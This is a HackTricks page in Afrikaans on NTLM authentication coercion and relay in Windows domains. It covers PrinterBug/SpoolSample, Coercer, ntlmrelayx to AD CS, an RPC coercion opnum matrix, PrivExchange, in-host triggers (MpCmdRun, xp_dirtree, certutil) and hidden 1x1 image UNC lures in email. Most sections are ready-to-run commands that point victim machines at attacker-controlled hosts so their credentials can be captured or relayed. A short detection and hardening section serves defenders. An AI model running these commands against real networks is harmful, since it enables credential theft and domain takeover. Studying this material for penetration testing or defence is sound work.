# <span class="translation-source-anchor" id="force-ntlm-privileged-authentication"></span>Dwing NTLM-bevoorregte verifikasie af

{{#include ../../banners/hacktricks-training.md}}

## SharpSystemTriggers

[**SharpSystemTriggers**](https://github.com/cube0x0/SharpSystemTriggers) is ’n **versameling** **snellers vir afstandverifikasie** wat in C# gekodeer is met behulp van die MIDL-samesteller om afhanklikhede van derde partye te vermy.

## <span class="translation-source-anchor" id="spooler-service-abuse"></span>Misbruik van die Spooler-diens

As die _**Print Spooler**_ -diens **geaktiveer** is, kan jy reeds bekende AD-bewyse gebruik om die Domeinbeheerder se drukbediener te **versoek** om ’n **opdatering** oor nuwe drukwerk te gee, en dit bloot sê om **die kennisgewing na ’n stelsel te stuur**.\
Let daarop dat wanneer die drukker die kennisgewing na ’n arbitrêre stelsel stuur, dit by daardie **stelsel** moet **verifieer** . ’n Aanvaller kan dus die _**Print Spooler**_ -diens teen ’n arbitrêre stelsel laat staaf, en die diens sal die **rekenaarrekening gebruik** vir hierdie verifikasie.

Onder die enjinkap misbruik die klassieke **PrinterBug** -primitief **`RpcRemoteFindFirstPrinterChangeNotificationEx`** oor **`\\PIPE\\spoolss`**. Die aanvaller maak eers ’n handvatsel na ’n drukker/bediener oop en gee dan ’n vals kliëntnaam in `pszLocalMachine` op, sodat die teiken-spooler ’n kennisgewingkanaal **terug na die aanvallerbeheerde gasheer** skep. Daarom is die gevolg **afdwinging van uitgaande verifikasie** , eerder as direkte kode-uitvoering.<sup>[[2]](#references)</sup>\
As jy op soek is na **RCE/LPE** in die spooler self, kyk na [PrintNightmare](printnightmare.md). Hierdie bladsy fokus op **afdwinging en relaying**.

### <span class="translation-source-anchor" id="finding-windows-servers-on-the-domain"></span>Soek Windows-bedieners in die domein

Gebruik PowerShell om Windows-gashere te lys. Bedieners is gewoonlik die teikens met die hoogste prioriteit, so fokus eers op hulle:

```bash
Get-ADComputer -Filter {(OperatingSystem -like "*Windows Server*") -and (Enabled -eq $true)} -Properties DNSHostName |
  Select-Object -ExpandProperty DNSHostName > servers.txt
```

### <span class="translation-source-anchor" id="finding-spooler-services-listening"></span>Soek luisterende Spooler-dienste

Gebruik ’n effens aangepaste weergawe van @mysmartlogin (Vincent Le Toux) se [SpoolerScanner](https://github.com/NotMedic/NetNTLMtoSilverTicket) om te kyk of die Spooler-diens luister:

```bash
. .\Get-SpoolStatus.ps1
ForEach ($server in Get-Content servers.txt) {Get-SpoolStatus $server}
```

Jy kan ook `rpcdump.py` op Linux gebruik en na die **MS-RPRN** -protokol soek:

```bash
rpcdump.py DOMAIN/USER:PASSWORD@SERVER.DOMAIN.COM | grep MS-RPRN
```

Of toets gashere vinnig vanaf Linux met **NetExec/CrackMapExec**:

```bash
nxc smb targets.txt -u user -p password -M spooler
```

As jy **afdwingingsvlakke wil opspoor** in plaas daarvan om net te kyk of die spooler-eindpunt bestaan, gebruik **Coercer se skandeermodus**:<sup>[[5]](#references)</sup>

```bash
coercer scan -u user -p password -d domain -t TARGET --filter-protocol-name MS-RPRN
coercer scan -u user -p password -d domain -t TARGET --filter-pipe-name spoolss
```

Dit is nuttig omdat die eindpunt in EPM slegs aandui dat die drukker-RPC-koppelvlak geregistreer is. Dit **waarborg nie** dat elke afdwingingsmetode met jou huidige regte bereikbaar is, of dat die gasheer ’n bruikbare verifikasievloei sal uitstuur nie.

### <span class="translation-source-anchor" id="ask-the-service-to-authenticate-against-an-arbitrary-host"></span>Laat die diens teen ’n arbitrêre gasheer staaf

Jy kan [SpoolSample vanaf die oorspronklike bewaarplek](https://github.com/leechristensen/SpoolSample) saamstel.

```bash
SpoolSample.exe <TARGET> <RESPONDERIP>
```

of gebruik [**dementor.py van 3xocyte**](https://github.com/NotMedic/NetNTLMtoSilverTicket) of [**printerbug.py**](https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py) as jy Linux gebruik

```bash
python dementor.py -d domain -u username -p password <RESPONDERIP> <TARGET>
printerbug.py 'domain/username:password'@<Printer IP> <RESPONDERIP>
```

Met **Coercer** kan jy die spooler-koppelvlakke direk teiken en vermy om te raai watter RPC-metode blootgestel is:<sup>[[5]](#references)</sup>

```bash
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-protocol-name MS-RPRN
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-method-name RpcRemoteFindFirstPrinterChangeNotificationEx
```

### <span class="translation-source-anchor" id="modern-rpc-over-tcp-callbacks"></span>Moderne RPC-oor-TCP-terugroepe

Moenie aanvaar dat ’n suksesvolle `RpcRemoteFindFirstPrinterChangeNotificationEx`-aanroep verkeer op TCP/445 moet oplewer nie. **Windows 11 22H2 en later gebruik RPC oor TCP by verstek vir drukkommunikasie**; RPC oor benoemde pype is gedeaktiveer, tensy ’n beleid of `RpcUseNamedPipeProtocol=1` dit weer aktiveer. Gevolglik kan verouderde luisteraars wat slegs SMB ondersteun, aandui dat die sneller gestuur is, maar nooit die terugroep ontvang nie. Microsoft dokumenteer TCP/135 (Endpoint Mapper) plus dinamiese RPC-poorte vir normale druk-RPC, en organisasies kan hierdie reeks beperk of ’n vaste druk-RPC-poort kies.<sup>[[10]](#references)</sup>

Huidige **Impacket `ntlmrelayx.py`** sluit ’n RPC-aflosbediener en ’n klein Endpoint Mapper in, wat by verstek op TCP/135 geaktiveer is. Hierdie ondersteuning is in Junie 2025 saamgevoeg, spesifiek met ’n gedemonstreerde PrinterBug-na-AD-CS-ketting, wat dit moontlik maak om die geverifieerde RPC-terugroep af te los, selfs wanneer die slagoffer nie na SMB/WebDAV terugval nie.<sup>[[11]](#references)</sup>

RPC-aflos-/EPM-ondersteuning is ingesluit in **Impacket 0.13.0 en later**. Voordat jy ’n ontbrekende TCP/135-luisteraar begin ontfout, maak seker dat ’n ouer verpakte `ntlmrelayx.py` nie uitgevoer word nie; die hulpuitvoer behoort albei RPC-bedienerskakelaars te wys.<sup>[[12]](#references)</sup>

```bash
python3 -m pip show impacket | grep '^Version:'
ntlmrelayx.py -h | grep -E -- '--rpc-port|--no-rpc-server'
```

```bash
# Recent Impacket: the RPC/EPM listener starts automatically on TCP/135
# Use --template DomainController instead when coercing a DC
sudo ntlmrelayx.py -t 'http://ca.corp.local/certsrv/certfnsh.asp' \
  --adcs --template Machine -smb2support

# Trigger after the listener is ready; use a name/address reachable by the victim
printerbug.py 'corp.local/user:password'@TARGET ATTACKER_FQDN
```

Soek in die aflosuitvoer na `Setting up RPC Server on port 135` en `RPCD: Received connection`. As die RPC-aanroep ’n verwagte fout teruggee, maar niks die luisteraar bereik nie, kontroleer die slagoffer se druk-RPC-vervoerbeleid, uitgaande filtering, DNS-resolusie en of ’n ander proses reeds TCP/135 gebruik. Maak ook seker dat `ntlmrelayx` nie met `--no-rpc-server` begin is nie.

### <span class="translation-source-anchor" id="forcing-http-instead-of-smb-with-webclient"></span>Dwing HTTP af in plaas van SMB met WebClient

Op stelsels wat steeds **RPC oor benoemde pype** gebruik (verouderde weergawes of gedrag wat deur ’n beleid herstel is), lewer die klassieke PrinterBug gewoonlik ’n **SMB** -stawing aan `\\attacker\share` op, wat steeds nuttig is vir **vaslegging**, **aflos na HTTP-teikens** of **aflos waar SMB-ondertekening ontbreek**.\
Die aflos van **SMB na SMB** word egter dikwels deur **SMB-ondertekening** geblokkeer, dus verkies operateurs dalk om eerder **HTTP/WebDAV** -stawing af te dwing. Dit is nie ’n terugvalopsie vir die RPC-oor-TCP-gedrag wat hierbo beskryf is nie.

As die teiken die **WebClient** -diens laat loop, kan die luisteraar gespesifiseer word in ’n formaat wat Windows **WebDAV oor HTTP** laat gebruik:

```bash
printerbug.py 'domain/username:password'@TARGET 'ATTACKER@80/share'
coercer coerce -u user -p password -d domain -t TARGET -l ATTACKER --http-port 80 --filter-protocol-name MS-RPRN
```

Dit is veral nuttig wanneer dit gekombineer word met **`ntlmrelayx --adcs`** of ander HTTP-aflos-teikens, omdat dit vermy dat daar op SMB-aflosbaarheid van die afgedwonge verbinding staatgemaak word. Die belangrike voorbehoud is dat **WebClient aan die gang moet wees** op die slagoffer sodat die HTTP/WebDAV-variant kan werk.

### <span class="translation-source-anchor" id="combining-with-unconstrained-delegation"></span>Kombinasie met onbeperkte delegering

As ’n aanvaller ’n rekenaar gekompromitteer het wat vir [Onbeperkte delegering](unconstrained-delegation.md) opgestel is, kan hulle **die drukker dwing om by daardie rekenaar te staaf**. Die drukkerrekenaarrekening se **TGT** word dan in die geheue op die gasheer met onbeperkte delegering gekas, waar die aanvaller dit met [Pass the Ticket](pass-the-ticket.md) kan bekom en hergebruik.

### <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>Notas oor opsporing en verharding

Die betroubaarste manier om PrinterBug van ’n domeinbeheerder, PAW of bediener wat nie drukwerk doen nie, te verwyder, is om die Spooler te stop en te deaktiveer. Waar drukwerk nodig is, verhard elke moontlike aflosbestemming (SMB-bedienerondertekening, LDAP-ondertekening/kanaalbinding en EPA op HTTP-dienste soos AD CS) eerder as om aan te neem dat die blokkering van TCP/445 op die terugroeppad voldoende is.<sup>[[1]](#references)</sup>

```powershell
Stop-Service Spooler -Force
Set-Service Spooler -StartupType Disabled
```

As die gasheer steeds **plaaslike drukwerk** benodig, is die GPO `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled` ’n meer beperkte beheermaatreël. Dit verhoed dat die spooler afgeleë kliëntverbindings (en drukkerdeling) aanvaar, terwyl die diens plaaslik beskikbaar bly; herbegin die spooler nadat jy dit toegepas het en herhaal dan die MS-RPRN-bereikbaarheidstoetse hierbo.<sup>[[13]](#references)</sup>

Opsporing behoort ’n geverifieerde oproep na MS-RPRN UUID `12345678-1234-abcd-ef00-0123456789ab` in verband te bring met ’n onmiddellike uitgaande SMB-, HTTP- of RPC-verbinding vanaf die spooler-gasheer, veral opnum 62/65 met ’n nie-plaaslike terugbelwaarde. Stel ’n basislyn op van **koppelvlak-UUID/opnum- en bron-/bestemmingspare**, nie net toegang tot `\PIPE\spoolss` nie, omdat huidige drukstapels die terugbelverbinding via RPC-oor-TCP kan maak.<sup>[[1]](#references)[[10]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="rpc-force-authentication"></span>RPC-dwingverifikasie

[Af dwing](https://github.com/p0dalirius/Coercer)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="rpc-unc-path-coercion-matrix-interfacesopnums-that-trigger-outbound-auth"></span>RPC-UNC-pad-dwingmatriks (koppelvlakke/opnums wat uitgaande verifikasie aktiveer)
- MS-RPRN (Afgeleë protokol vir die drukstelsel)
  - Pyp: \\PIPE\\spoolss
  - Koppelvlak-UUID: 12345678-1234-abcd-ef00-0123456789ab
  - Operasienommers: 62 RpcRemoteFindFirstPrinterChangeNotification; 65 RpcRemoteFindFirstPrinterChangeNotificationEx
  - Gereedskap: PrinterBug / SpoolSample / Coercer<sup>[[1]](#references)[[6]](#references)</sup>
- MS-PAR (Asinchrone afgeleë drukstelsel)
  - Pyp: \\PIPE\\spoolss
  - Koppelvlak-UUID: 76f03f96-cdfd-44fc-a22c-64950a001209
  - Notas: asinchrone drukkoppelvlak op dieselfde spooler-pyp; gebruik Coercer om bereikbare metodes op ’n bepaalde gasheer op te som<sup>[[1]](#references)[[6]](#references)</sup>
- MS-EFSR (Afgeleë protokol vir die enkripterende lêerstelsel)
  - Pype: \\PIPE\\efsrpc (ook via \\PIPE\\lsarpc, \\PIPE\\samr, \\PIPE\\lsass, \\PIPE\\netlogon)
  - Koppelvlak-UUID’s: c681d488-d850-11d0-8c52-00c04fd90f7e ; df1941c5-fe89-4e79-bf10-463657acf44d
  - Opnums wat dikwels misbruik word: 0, 4, 5, 6, 7, 12, 13, 15, 16
  - Gereedskap: PetitPotam<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>
- MS-DFSNM (DFS-naamruimtebestuur)
  - Pyp: \\PIPE\\netdfs
  - Koppelvlak-UUID: 4fc742e0-4a10-11cf-8273-00aa004ae673
  - Operasienommers: 12 NetrDfsAddStdRoot; 13 NetrDfsRemoveStdRoot
  - Nutsmiddel: DFSCoerce<sup>[[1]](#references)[[6]](#references)[[8]](#references)</sup>
- MS-FSRVP (Lêerbediener-afgeleë VSS)
  - Pyp: \\PIPE\\FssagentRpc
  - IF-UUID: a8e0653c-2744-4389-a61d-7373df8b2292
  - Operasienommers: 8 IsPathSupported; 9 IsPathShadowCopied
  - Nutsmiddel: ShadowCoerce<sup>[[1]](#references)[[6]](#references)[[9]](#references)</sup>
- MS-EVEN (Gebeurtenislog-afstandbeheer)
  - Pyp: \\PIPE\\even
  - IF-UUID: 82273fdc-e32a-18c3-3f78-827929dc23ea
  - Opnum: 9 ElfrOpenBELW
  - Nutsmiddel: CheeseOunce<sup>[[1]](#references)</sup>

Nota: Hierdie metodes aanvaar parameters wat 'n UNC-pad kan bevat (bv. `\\attacker\share`). Wanneer dit verwerk word, sal Windows by daardie UNC-pad staaf (masjien-/gebruikerkonteks), wat NetNTLM-vaslegging of -aanstuur moontlik maak.\
Vir uitbuiting van die spooler bly **MS-RPRN-opnum 65** die algemeenste en bes gedokumenteerde primitief, omdat die protokolspesifikasie uitdruklik meld dat die bediener 'n kennisgewingkanaal terug na die kliënt skep wat deur `pszLocalMachine` gespesifiseer word.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="ms-even-elfropenbelw-opnum-9-coercion"></span>MS-EVEN: ElfrOpenBELW (opnum 9)-afdwinging
- Koppelvlak: MS-EVEN oor \\PIPE\\even (IF-UUID 82273fdc-e32a-18c3-3f78-827929dc23ea)<sup>[[3]](#references)</sup>
- Oproepsekwensie: ElfrOpenBELW(UNCServerName, BackupFileName="\\\\attacker\\share\\backup.evt", MajorVersion=1, MinorVersion=1, LogHandle)<sup>[[4]](#references)</sup>
- Uitwerking: die teiken probeer om die verskafde rugsteunlogpad oop te maak en staaf by die aanvallerbeheerde UNC-pad.<sup>[[1]](#references)</sup>
- Praktiese gebruik: dwing Tier 0-bates (DC/RODC/Citrix/ens.) om NetNTLM uit te stuur, en stuur dit dan aan na AD CS-eindpunte (ESC8/ESC11-scenario's) of ander bevoorregte dienste.<sup>[[1]](#references)</sup>

## PrivExchange

Die `PrivExchange`-aanval is die gevolg van 'n kwesbaarheid in die **Exchange Server-kenmerk `PushSubscription`**. Hierdie kenmerk stel enige domeingebruiker met 'n posbus in staat om die Exchange-bediener te dwing om oor HTTP by enige gasheer wat deur die kliënt verskaf word, te staaf.

Die **Exchange-diens loop by verstek as SYSTEM** en het buitensporige voorregte (spesifiek het dit **WriteDacl-voorregte op die domein voor die 2019 Cumulative Update**). Hierdie kwesbaarheid kan uitgebuit word om die **aanstuur van inligting na LDAP moontlik te maak en daarna die domein se NTDS-databasis te onttrek**. In gevalle waar aanstuur na LDAP nie moontlik is nie, kan hierdie kwesbaarheid steeds gebruik word om aan ander gashere binne die domein aan te stuur en daar te verifieer. Suksesvolle uitbuiting van hierdie aanval verleen onmiddellik toegang tot die domeinadministrateur met enige geverifieerde domeingebruikerrekening.

## <span class="translation-source-anchor" id="inside-windows"></span>Binne Windows

As jy reeds binne die Windows-masjien is, kan jy Windows dwing om met bevoorregte rekeninge aan ’n bediener te koppel met:

### Defender MpCmdRun

```bash
C:\ProgramData\Microsoft\Windows Defender\platform\4.18.2010.7-0\MpCmdRun.exe -Scan -ScanType 3 -File \\<YOUR IP>\file.txt
```

### MSSQL

```sql
EXEC xp_dirtree '\\10.10.17.231\pwn', 1, 1
```

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner)

```shell
# Issuing NTLM relay attack on the SRV01 server
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250
```

Of gebruik hierdie ander tegniek: [https://github.com/p0dalirius/MSSQL-Analysis-Coerce](https://github.com/p0dalirius/MSSQL-Analysis-Coerce)

### Certutil

Dit is moontlik om die certutil.exe lolbin (’n Microsoft-ondertekende binêre lêer) te gebruik om NTLM-verifikasie af te dwing:

```bash
certutil.exe -syncwithWU  \\127.0.0.1\share
```

## <span class="translation-source-anchor" id="html-injection"></span>HTML-inspuiting

### <span class="translation-source-anchor" id="via-email"></span>Via e-pos

As jy die **e-posadres** ken van die gebruiker wat by ’n masjien aanmeld wat jy wil kompromitteer, kan jy hom eenvoudig ’n **e-pos met ’n 1x1-prent** stuur, soos

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

Wanneer die slagoffer dit oopmaak, probeer Windows om te verifieer.

### MitM

As jy ’n MitM-aanval kan uitvoer en HTML in ’n bladsy kan invoeg wat die slagoffer bekyk, probeer om ’n prent in te voeg, soos:

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

## <span class="translation-source-anchor" id="other-ways-to-force-and-phish-ntlm-authentication"></span>Ander maniere om NTLM-verifikasie af te dwing en te lok


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

## <span class="translation-source-anchor" id="cracking-ntlmv1"></span>Kraak van NTLMv1

As jy [NTLMv1-uitdagings kan vaslê, lees hier hoe om hulle te kraak](../ntlm/index.html#ntlmv1-attack).\
_Onthou dat jy Responder se uitdaging op "1122334455667788" moet stel om NTLMv1 te kraak_



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Unit 42 – Verifikasiemisdwinging bly ontwikkel](https://unit42.paloaltonetworks.com/authentication-coercion/)
- [2] [Microsoft – MS-RPRN: RpcRemoteFindFirstPrinterChangeNotificationEx (Operasienommer 65)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/eb66b221-1c1f-4249-b8bc-c5befec2314d)
- [3] [Microsoft – MS-EVEN: Gebeurtenislogboek-afstandprotokol](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/55b13664-f739-4e4e-bd8d-04eeda59d09f)
- [4] [Microsoft – MS-EVEN: ElfrOpenBELW (Operasienommer 9)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/4db1601c-7bc2-4d5c-8375-c58a6f8fc7e1)
- [5] [p0dalirius – Coercer](https://github.com/p0dalirius/Coercer)
- [6] [p0dalirius – Windows-metodes vir gedwonge verifikasie](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [7] [PetitPotam (MS-EFSR)](https://github.com/topotam/PetitPotam)
- [8] [DFSCoerce (MS-DFSNM)](https://github.com/Wh04m1001/DFSCoerce)
- [9] [ShadowCoerce (MS-FSRVP)](https://github.com/ShutdownRepo/ShadowCoerce)
- [10] [Microsoft – RPC-verbindingsopdaterings vir drukwerk in Windows 11](https://learn.microsoft.com/en-us/troubleshoot/windows-client/printing/windows-11-rpc-connection-updates-for-print)
- [11] [Fortra Impacket – RPC-aflosbediener en eindpuntkarteerder vir ntlmrelayx](https://github.com/fortra/impacket/pull/1974)
- [12] [Fortra Impacket 0.13.0-vrystelling](https://github.com/fortra/impacket/releases/tag/impacket_0_13_0)
- [13] [Microsoft – Beleid-CSP: Laat die drukspooler toe om kliëntverbindings te aanvaar](https://learn.microsoft.com/en-us/windows/client-management/mdm/policy-csp-admx-printing2)
{{#include ../../banners/hacktricks-training.md}}
